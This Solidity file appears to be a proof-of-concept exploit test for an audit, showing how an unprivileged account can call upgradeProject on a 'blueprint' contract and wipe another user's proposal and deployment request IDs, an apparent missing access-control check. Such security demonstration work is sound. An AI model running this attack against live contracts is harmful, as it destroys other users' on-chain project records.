// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_421_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);

        bytes32 pid = keccak256("alice-project-l09");

        // Alice creates a project with a deployment request.
        vm.prank(alice);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");

        // Confirm the deployment request exists before the attack.
        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertGt(beforeIds.length, 0, "deployment request not created");

        // Bob, an unprivileged caller, nullifies Alice's project request IDs.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        // The deployment request ID is now wiped.
        (, bytes32 proposalId, bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(proposalId, bytes32(0), "proposal request id not nullified");
        assertEq(afterIds.length, 0, "deployment request id not nullified");
    }
}
